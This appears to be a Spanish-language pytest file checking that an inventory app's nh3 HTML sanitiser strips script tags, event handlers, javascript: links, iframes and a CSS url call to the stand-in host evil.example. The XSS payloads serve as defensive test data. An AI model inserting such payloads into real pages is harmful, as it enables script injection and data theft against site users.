"""Salida HTML: nh3 en un único punto de render. Sin red."""

import pathlib
import re

import pytest

import estilo
from stock import Producto


@pytest.mark.parametrize("ataque, prohibido", [
    ('<script>alert(1)</script><div class="x">ok</div>', "<script"),
    ('<img src=x onerror="alert(1)">', "onerror"),
    ('<div onclick="robar()">x</div>', "onclick"),
    ('<a href="javascript:alert(1)">x</a>', "javascript:"),
    ('<i style="width:10%;background:url(https://evil.example/?d=1);position:fixed">x</i>', "evil.example"),
    ('<iframe src="https://evil.example"></iframe>', "<iframe"),
    ('<style>body{display:none}</style>', "<style"),
])
def test_nh3_elimina_lo_que_no_esta_en_la_lista_blanca(ataque, prohibido):
    assert prohibido not in estilo.html_seguro(ataque)


def _producto(**k):
    base = dict(id=2, nombre="Taladro percutor", categoria="Herramientas", stock_actual=3,
                stock_minimo=5, precio_unitario=45000, proveedor_email="p@example.com")
    base.update(k)
    return Producto(**base)


def _normal(html):
    return re.sub(r"\s+", " ", html.replace(";", "; ")).replace("; \"", "\"").strip()


@pytest.mark.parametrize("bloque", [
    estilo.seccion("Pendientes de", "aprobación", "nota"),
    estilo.tarjetas([_producto(), _producto(id=3, nombre="Pan de molde", stock_actual=40)]),
    estilo.pendiente({"tipo": "reposicion", "id": 1, "cantidad": 5, "producto": "Pan"}),
    estilo.pendiente({"tipo": "correo", "id": 2, "destinatario": "p@example.com", "asunto": "Orden"}),
    '<div class="acceso-ok">Sesión de dueño activa</div>',
])
def test_los_bloques_propios_pasan_sin_cambios(bloque):
    assert _normal(estilo.html_seguro(bloque)) == _normal(bloque)


def test_nombre_con_html_de_la_base_queda_como_texto():
    html = estilo.tarjetas([_producto(nombre='<img src=x onerror="alert(1)">Taladro')])
    limpio = estilo.html_seguro(html)
    assert "<img" not in limpio and "&lt;img" in limpio


def test_unico_punto_con_unsafe_allow_html():
    raiz = pathlib.Path(estilo.__file__).parent
    usos = {p.name: len(re.findall(r"unsafe_allow_html\s*=\s*True", p.read_text()))
            for p in raiz.glob("*.py") if not p.name.startswith("test_")}
    assert {k: v for k, v in usos.items() if v} == {"estilo.py": 1}
